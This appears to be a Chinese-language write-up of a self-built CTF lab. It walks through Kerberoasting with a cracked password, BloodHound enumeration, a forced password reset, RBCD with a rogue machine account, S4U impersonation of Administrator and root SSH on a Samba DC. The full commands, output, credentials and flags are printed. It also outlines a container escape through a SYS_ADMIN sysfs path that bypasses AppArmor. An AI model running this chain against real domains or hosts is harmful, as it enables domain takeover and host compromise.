eef7cffcca3bd74af6938fea51ed1c6de51e9d703a183c73493ce0edc74b08143a297ba5d2e9a8400ac2ed082ed51daa54a1d777b95069ee507ad45a11e05b35d7395f29e2576d29fcc86e2b1b627209bde0ff1d7b5a6a4dc638372053b44645fa163838538e50d8c4c757e1f0c72f7ec281bcbcfb87e2d465b56927af1c5725735d3db6c6cae6c3fae21472c7ba11efaec76c828020809cc8ac92c7e7d90b6f3e36b5cedf3473c144d455933dcf9777efae8af846d7e97d8edf37a7fa474eff8929c2c6ec8f127bfd67060ca925a7b8a0ddfd32edb0ae3941db78af5daee64b9173d4dab8416665a1513b030ca6d86b6ad0a936fec4f7cd31cc1867b88740496c272a8bd6dab0e47e07387220e970b3536befde77dcd303fbeafdd55daf32e1ca6
```

跑出来密码

**这个发布的靶机密码改成rockyou中的密码**

```bash
┌──(root㉿MJ)-[/tmp/test/maze]
└─# hashcat -m 13100 hash.txt --show
$krb5tgs$23$*lemon$CORP.LOCAL$lemon*$4166697e4341477f3a641fbe548c3b31$68705fadaaf471ce1b97bbdfb0526414c2151673f8005bd769dec5f1f93caa3dad0618b37776e4e48b7cb6a5ccfa79e8829546caad85dc317a4ae4851640e942e87643351f3c4f28339f7e19a245760eb85212e827af8d5ecaab88b81171a446768f1db97d76443a8e9a8c20b72bf66d29e216da9b9a5f84878b53fbaaa7f2c55a5fb87cf302471f7b4a8b0590f02d8a576cdd7c422329d8d6c0eee872b09d1b0937f29b7c3cf3d833a5f1d00f3dbea004c1f4772d85059e17385ae31ca964aba8256520f79dffbc18cf1ace6db5a3e4d13691bd46cb40823d9b405e6912cc56f0fe664185eabb756d3220d939185c9ffc627124cebae602790e095a28d85a0cb42ea6e71f18a81fafe289f8ab6363fc77055eac4ca409c689dd10c1e124e1f2541952d3f22ebd8e5002658e815a72d2b9f3623b2e1d462132450c55d64ed60505d3e750070d104e37eff206ed2b2bf3a93fa6b6fd09e27390d8dbbb8a85a5c91bd6126f3f1f5117c469c30378905ef9050e20470e662fc5c7d3917038db701d6e1e9ca8ac83e038dd7963b1c6163af3c3156a8c865772ad2d08bc22a3232364016f9af9e04426e3842e48b59e7bdd5566f7de0d47e1b3848ab01fc0e4c1ece2cd8a79e25dd16451cabe81030f02581181ef686a6400c66ec926e60986d0ce29b1533b16c8c487829688e898be68dce4e34eba854bcffe893f4317c678f352e69e9b0964e876d91d8300153bc2c6a8ea5748c622a22ccb076fa0cfd329567f73e52a26a45d2b0e42157cd7602effeca499aad5ffa1c9d5539730d5e5757ec24c469bf75cf112ac53e236a25f5c5afb68b9229a37dadf2226d6c7eeb176b65b8435c3d76463f80f7b1db9edd4bd8c36b21c441190e51665e2af5b15fe220aa94c5f024aad4d79a1159f76f0fcbe19a717531602e94b01881e1af45a544a2c0bb5adada7ca92e354935e062adb6b8cc33b56423092b6346f5c64c14d8a635a7fe8e4480dfe89d254d4cceaaf068e64f33ea02eef7cffcca3bd74af6938fea51ed1c6de51e9d703a183c73493ce0edc74b08143a297ba5d2e9a8400ac2ed082ed51daa54a1d777b95069ee507ad45a11e05b35d7395f29e2576d29fcc86e2b1b627209bde0ff1d7b5a6a4dc638372053b44645fa163838538e50d8c4c757e1f0c72f7ec281bcbcfb87e2d465b56927af1c5725735d3db6c6cae6c3fae21472c7ba11efaec76c828020809cc8ac92c7e7d90b6f3e36b5cedf3473c144d455933dcf9777efae8af846d7e97d8edf37a7fa474eff8929c2c6ec8f127bfd67060ca925a7b8a0ddfd32edb0ae3941db78af5daee64b9173d4dab8416665a1513b030ca6d86b6ad0a936fec4f7cd31cc1867b88740496c272a8bd6dab0e47e07387220e970b3536befde77dcd303fbeafdd55daf32e1ca6:Lemon@2026
```

bloodhound收集下域内信息，这里正常版本会有报错，让ai修一下

```bash
┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q python3 bloodhound.py --zip -c All -w 1 --disable-pooling --auth-method simple -d corp.local -u lemon -dc dc01.corp.local --dns-tcp -ns 172.31.20.20
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
Password:
INFO: Found AD domain: corp.local
INFO: Connecting to LDAP server: dc01.corp.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.corp.local
INFO: Found 34 users
INFO: Found 42 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 36 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 1 workers
INFO: Querying computer: dc01.corp.local
INFO: Done in 00M 05S
INFO: Compressing output into 20261029190504_bloodhound.zip
```


最关键的lemon能强制改yliken的密码，yliken对DC有GenericWrite，利用路径就很明显了，**lemon改yliken的密码，然后拿yliken身份打RBCD或者影子凭证**（没试）

![Pasted image 20261029190955.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@05c6493c4a55a797eb9e11521bae3722635611ba/images/xiyi2-mj/Pasted%20image%2020261029190955.png)

**改密码**

```bash
┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q impacket-changepasswd 'corp.local/yliken@172.31.20.20' -altuser 'corp.local/lemon' -altpass 'Lemon@2026' -newpass 'NewP@ssw0rd2026!' -reset -protocol ldap -dc-ip 172.31.20.20
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Setting the password of corp.local\yliken as corp.local\lemon
[*] Password was changed successfully for CN=yliken,CN=Users,DC=corp,DC=local
```

**加机器账户**

```bash
┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q impacket-addcomputer 'corp.local/yliken:NewP@ssw0rd2026!' -computer-name 'EVILPC$' -computer-pass 'EvilPC_Pass123!' -dc-ip 172.31.20.20
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account EVILPC$ with password EvilPC_Pass123!.
```


**加委派**(这里impacket一直不成功，有点问题)

```bash
┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q bloodyAD -d corp.local -u yliken -p 'NewP@ssw0rd2026!' --host 172.31.20.20 add rbcd 'DC01$' 'EVILPC$'
[!] No security descriptor has been returned, a new one will be created
[+] EVILPC$ can now impersonate users on DC01$ via S4U2Proxy
[+] e.g. badS4U2proxy 'kerberos+pw://corp.local\yliken:NewP%40ssw0rd2026%21@172.31.20.20/?serverip=172.31.20.20' 'HOST/DC01$@corp.local' 'Administrator@corp.local'
```

**拿域管票据**(samba一堆狗问题)

```bash
┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q kinit -V 'EVILPC$' <<< 'EvilPC_Pass123!'
Using default cache: /tmp/krb5cc_0
Using principal: EVILPC$@CORP.LOCAL
Password for EVILPC$@CORP.LOCAL:
Authenticated to Kerberos v5

┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# export KRB5CCNAME=/tmp/krb5cc_0

┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# pc -q kvno -I Administrator -P --out-cache /tmp/admin-host.ccache host/dc01.corp.local
host/dc01.corp.local@CORP.LOCAL: kvno = 2

┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# export KRB5CCNAME=FILE:/tmp/admin-host.ccache

┌──(root㉿MJ)-[/tmp/test/goad/BloodHound-simple]
└─# ssh -o 'ProxyCommand=socat - SOCKS5-CONNECT:127.0.0.1:1081:dc01.corp.local:22' -o GSSAPIAuthentication=yes -o GSSAPITrustDns=no root@dc01.corp.local

root@dc01:~# id
uid=0(root) gid=0(root) groups=0(root)
```

也不知道为什么这里pc -q一直上不去



# flag

```bash
udf-shell$ cat user.txt
LAB{6ce1e052d435f0e80b2ad9b471619b0f8620f75c}
udf-shell$ pwd
/root/33796e82bcc388d6c46789fabc3461f0user

root@dc01:~# cat root.txt
LAB{4e2450db9d7bdfe7c3c3b307f2369e26a6e4b3aa}
```

# 非预期逃逸

之前在配置dc01时

`dc_data:/var/lib/samba`：用于持久化 Samba AD 数据库、SYSVOL、账号改密和 RBCD 状态 rw

`dc_root:/root`：多余产物，可删但是不影响利用路径 rw

`SYS_ADMIN`：Samba 初始化 SYSVOL 时，需要向命名卷写 `security.NTACL` 扩展属性


```
容器内写入 /root/evil.sh
        ↓
宿主机实际文件位于 /var/lib/docker/volumes/ctflab_dc_root/_data/evil.sh
        ↓
利用 SYS_ADMIN 访问可写的内核 sysfs 节点（new mount API绕过AppArmor）
        ↓
让宿主机内核按宿主路径执行该文件
```

按照这个利用路径即使去掉dc_root的挂载或改成ro，一样可以通过dc_data来逃逸，而dc_data的rw是必须的，所以导致了逃逸到宿主的可能性，绕过AppArmor的手法有被提到过

https://github.com/azqzazq1/LID


![475136f804c396ed3d03174c7d56ac03.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@b9c037cd987405bb1aeab581448cc382dc59fc7f/images/xiyi2-mj/475136f804c396ed3d03174c7d56ac03.png)
